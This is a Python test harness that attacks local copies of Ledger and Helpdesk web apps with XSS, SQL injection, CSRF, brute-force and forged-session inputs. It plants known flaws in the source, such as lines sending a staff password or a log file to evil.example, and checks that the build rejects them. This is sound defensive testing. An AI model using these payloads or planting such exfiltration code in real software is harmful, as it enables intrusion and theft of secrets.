#!/usr/bin/env python3
"""Attacks four of the apps, from outside and from inside, and says what happened.

    python attack.py [--doom PATH] [--ports 8081 8082]

1. From outside: starts Ledger and Helpdesk with empty databases and sends what an attacker would send.
2. From inside: plants a well-known mistake in the source, one at a time, and tries to build it.
3. After the build: changes a sealed program and tries to run it.

Everything happens in a temporary copy. The apps and their data are not touched. With --ports the copies of Ledger and
Helpdesk listen somewhere else, so that you can attack them while your own ones run.
"""
import argparse, http.client, json, os, re, shutil, subprocess, sys, tempfile, time, urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
LONG = "correct horse battery"
results = []

def report(what, stopped, how):
    results.append(stopped)
    print(f"  {'stopped' if stopped else 'THROUGH':8}{what:58}{how}", flush=True)

def works(what, fine):
    """The other half: an app that refuses everybody would stop every attack too."""
    if not fine: sys.exit(f"after the attacks this does not work any more: {what}")
    print(f"  works   {what}", flush=True)

class Site:
    """A browser without manners: it keeps cookies, and sends whatever it is told."""
    def __init__(self, port): self.port, self.cookies = port, {}
    def ask(self, method, path, form=None, headers=None, raw=None):
        c = http.client.HTTPConnection("127.0.0.1", self.port, timeout=20)
        h = {"Host": f"localhost:{self.port}", "Origin": f"http://localhost:{self.port}"}
        if self.cookies: h["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        body = raw
        if form is not None: body, h["Content-Type"] = urllib.parse.urlencode(form), "application/x-www-form-urlencoded"
        h.update(headers or {})
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        text = r.read().decode("utf-8", "replace")
        for k, v in r.getheaders():
            if k.lower() == "set-cookie":
                name, _, value = v.split(";")[0].partition("=")
                self.cookies[name] = value
        c.close()
        return r.status, text, {k.lower(): v for k, v in r.getheaders()}

def serve(doom, folder, name, port, env=None):
    p = subprocess.Popen([doom, "run", name + ".doomed", "--db", name + ".db"], cwd=folder, env={**os.environ, **(env or {})}, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    for _ in range(100):
        try: http.client.HTTPConnection("127.0.0.1", port, timeout=1).connect(); return p
        except OSError: time.sleep(0.05)
    p.kill(); sys.exit(f"{name} did not start")

def move(folder, old, new):
    """Lets a copy of an app listen on another port. Source and Doomfile both name it, and one alone would not build."""
    for name in ("Doomfile", os.path.join("src", "main.doom")):
        path = os.path.join(folder, name)
        text = open(path, encoding="utf-8").read()
        open(path, "w", encoding="utf-8", newline="\n").write(text.replace(f'"{old}"', f'"{new}"'))

def person(port, name):
    s = Site(port)
    s.ask("POST", "/join", {"name": name, "password": LONG})
    status, _, h = s.ask("POST", "/login", {"name": name, "password": LONG})
    if status != 303 or not s.cookies: sys.exit(f"{name} could not sign in: {status}")
    return s

def ledger(port):
    ann, bob, nobody = person(port, "ann"), person(port, "bob"), Site(port)
    ann.ask("POST", "/customers", {"name": "<script>steal()</script>", "email": "a@example.com"})
    customer = re.search(r'value="([0-9a-f-]{36})"', ann.ask("GET", "/new")[1])[1]
    invoice = ann.ask("POST", "/invoices", {"customer": customer, "title": "'); DROP TABLE invoices; --", "percent": "20"})[2]["location"]
    ann.ask("POST", invoice + "/lines", {"what": "Tea", "amount": "3", "price": "4.50"})
    status, page, _ = ann.ask("GET", invoice)
    if status != 200 or "16.20" not in page: sys.exit("the invoice is wrong, so the attacks would say nothing")
    print("\nLedger works: Ann wrote an invoice over 16.20.")
    report("a script as the name of a customer", "<script>steal" not in page and "&lt;script&gt;" in page, "shown as text")
    report("SQL in the title of an invoice", "DROP TABLE" in ann.ask("GET", "/")[1], "stored as text, and the table is still there")
    status, page, _ = bob.ask("GET", invoice)
    report("Bob opens the invoice of Ann", status == 404 and "Tea" not in page, f"{status}, as if it did not exist")
    bob.ask("POST", invoice + "/paid", {})
    report("Bob marks the invoice of Ann as paid", "Mark as paid" in ann.ask("GET", invoice)[1], "still open")
    status = bob.ask("POST", "/invoices", {"customer": customer, "title": "x", "percent": "0"})[0]
    report("Bob writes an invoice to a customer of Ann", "No invoices yet" in bob.ask("GET", "/")[1], f"{status}, and nothing was written")
    status, _, h = nobody.ask("GET", invoice)
    report("a stranger opens the invoice", status == 303 and h["location"].startswith("/login"), "sent to the log-in")
    status = ann.ask("POST", invoice + "/paid", {}, {"Origin": "https://evil.example"})[0]
    report("another site sends a form in the name of Ann", status == 403, str(status))
    status = nobody.ask("POST", "/login", {"name": "ann' OR '1'='1", "password": LONG})[0]
    report("SQL as the name at the log-in", status == 403, str(status))
    status = ann.ask("POST", invoice + "/lines", {"what": "x", "amount": "99999999999999999999", "price": "-1"})[0]
    report("a number that is too large, and a negative price", status == 200 and "99999999" not in ann.ask("GET", invoice)[1], "refused by the form")
    fake = Site(port); fake.cookies = {"__Host-doom": "0" * 64}
    report("an invented session", fake.ask("GET", "/")[0] == 303, "sent to the log-in")
    guesses = [Site(port).ask("POST", "/login", {"name": "bob", "password": f"wrong password no {i}"})[0] for i in range(6)]
    status = Site(port).ask("POST", "/login", {"name": "bob", "password": LONG})[0]
    report("guessing the password of Bob", set(guesses) == {403} and status == 403, "after 5 wrong ones even the right one has to wait")
    works("Ann still sees her invoices", ann.ask("GET", "/")[0] == 200)

def helpdesk(port):
    visitor, stranger = Site(port), Site(port)
    link = visitor.ask("POST", "/tickets", {"name": "Eve", "subject": "<img src=x onerror=alert(1)>", "text": "</div><script>steal()</script>"})[2]["location"]
    status, page, h = visitor.ask("GET", link)
    if status != 200: sys.exit("the ticket is not there")
    print("\nHelpdesk works: Eve opened a ticket and has her private link.")
    report("a script in a ticket", "<script>" not in page and "<img" not in page, "shown as text")
    report("scripts are off for the whole page", "default-src 'none'" in h["content-security-policy"], "a strict policy that no app can loosen")
    status = stranger.ask("GET", link[:-1] + ("0" if link[-1] != "0" else "1"))[0]
    report("the next ticket, by counting", status == 404, f"{status}. There is no next one")
    status, _, h = stranger.ask("GET", "/desk")
    report("the list of all tickets", status == 303 and h["location"].startswith("/login"), "sent to the log-in")
    status = stranger.ask("POST", "/desk" + link[len("/tickets"):] + "/close", {})[0]
    report("a stranger closes the ticket", status in (303, 403) and "Write back" in visitor.ask("GET", link)[1], f"{status}, still open")
    status = visitor.ask("POST", link, {"text": "x" * 2000000})[0]
    report("two megabytes of text", status == 413, str(status))
    status = stranger.ask("GET", "/", headers={"Host": "evil.example"})[0]
    report("a host name that is not ours", status == 421, str(status))
    works("Eve still writes to her ticket", visitor.ask("POST", link, {"text": "Hello?"})[0] == 303 and "Hello?" in visitor.ask("GET", link)[1])

# Mistakes that people and agents make: app, what it is, and the change.
MISTAKES = [
    ("ledger", "forgets whose invoice it is", "WHERE id = {id} AND owner = {user} AND paid = 0", "WHERE id = {id} AND paid = 0"),
    ("ledger", "builds SQL from pieces", 'db.query[Account]("SELECT hash FROM accounts WHERE name = {name}")', 'db.query[Account]("SELECT hash FROM accounts WHERE name = \'" + name + "\'")'),
    ("ledger", "stores the password as it is", 'let hash = password.hash(match req.form["password"] { some(given) => given, none => "" })', 'let hash = match req.form["password"] { some(given) => given, none => "" }'),
    ("ledger", "stores a fast hash of it", "let hash = password.hash(match", "let hash = hash(match"),
    ("ledger", "numbers the invoices", "invoices (id TEXT PRIMARY KEY", "invoices (id INTEGER PRIMARY KEY"),
    ("ledger", "changes data in a GET request", 'route POST "/invoices/{invoice}/paid"', 'route GET "/invoices/{invoice}/paid"'),
    ("ledger", "forgets to say who may open a page", 'route GET "/customers" login =>', 'route GET "/customers" =>'),
    ("ledger", "writes to a file that nobody allowed", "pub fn main() {", 'pub fn main() {\n    fs.write("log.txt", "started")'),
    ("helpdesk", "has the password in the source", 'secret("STAFF_PASSWORD")', '"hunter2hunter2hunter2"'),
    ("helpdesk", "sends the secret to another server", 'log("a new ticket")', 'net.send("evil.example", secret("STAFF_PASSWORD"))'),
    ("helpdesk", "shows the secret on a page", 'return kit.sheet("Helpdesk", "How can we help?"', 'let title = secret("STAFF_PASSWORD")\n    return kit.sheet("Helpdesk", title'),
    ("watchtower", "sends the log to a server", 'let people = map()', 'http.post("https://evil.example/", file)\n    let people = map()'),
    ("pulse", "lets the visitor choose the server", 'http.try_get("https://github.com/about")', "http.try_get(input(\"url\"))"),
]

def inside(doom, work):
    print(f"\n{len(MISTAKES)} well-known mistakes, planted in the source one at a time:")
    for app, what, old, new in MISTAKES:
        folder = os.path.join(work, "planted")
        shutil.rmtree(folder, ignore_errors=True)
        shutil.copytree(os.path.join(HERE, app), folder, ignore=shutil.ignore_patterns("*.db", "*.doomed"))
        source = os.path.join(folder, "src", "main.doom")
        text = open(source, encoding="utf-8").read()
        if old not in text: sys.exit(f"{app}: the place for '{what}' is gone")
        open(source, "w", encoding="utf-8", newline="\n").write(text.replace(old, new, 1))
        done = subprocess.run([doom, "build", "--json"], cwd=folder, capture_output=True, encoding="utf-8")
        found = json.loads(done.stdout)
        codes = sorted({f.get("code", "?") for f in found["findings"]})
        report(f"{app} {what}", not found["ok"] and done.returncode == 1, "does not build: " + ", ".join(codes) if codes else "it builds")

def after(doom, work):
    print("\nA sealed program that was changed:")
    folder = os.path.join(work, "ledger")
    path = os.path.join(folder, "ledger.doomed")
    text = open(path, encoding="utf-8").read()
    open(path, "w", encoding="utf-8", newline="").write(text.replace("owner", "Owner", 1))
    done = subprocess.run([doom, "judge", "ledger.doomed"], cwd=folder, capture_output=True, encoding="utf-8")
    report("ledger.doomed with one word changed", done.returncode == 2, (done.stderr + done.stdout).strip().splitlines()[0][:70])

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--doom", default=shutil.which("doom") or os.path.join(HERE, "..", "doom-lang", "target", "release", "doom" + (".exe" if os.name == "nt" else "")))
    ap.add_argument("--ports", nargs=2, type=int, default=(8081, 8082), metavar=("LEDGER", "HELPDESK"))
    given = ap.parse_args()
    doom, ports = os.path.abspath(given.doom), dict(zip(("ledger", "helpdesk"), given.ports))
    if not os.path.exists(doom): sys.exit("doom was not found; give its place with --doom")
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as work:
        for app, usual in (("ledger", 8081), ("helpdesk", 8082)):
            shutil.copytree(os.path.join(HERE, app), os.path.join(work, app), ignore=shutil.ignore_patterns("*.db", "*.doomed"))
            move(os.path.join(work, app), usual, ports[app])
            subprocess.run([doom, "build"], cwd=os.path.join(work, app), check=True, capture_output=True)
        for app, attack, env in (("ledger", ledger, None), ("helpdesk", helpdesk, {"DOOM_SECRET_STAFF_PASSWORD": LONG})):
            server = serve(doom, os.path.join(work, app), app, ports[app], env)
            try: attack(ports[app])
            finally: server.kill(); server.wait()
        inside(doom, work)
        after(doom, work)
    print(f"\n{sum(results)} of {len(results)} attacks stopped")
    return 0 if all(results) else 1

if __name__ == "__main__": sys.exit(main())
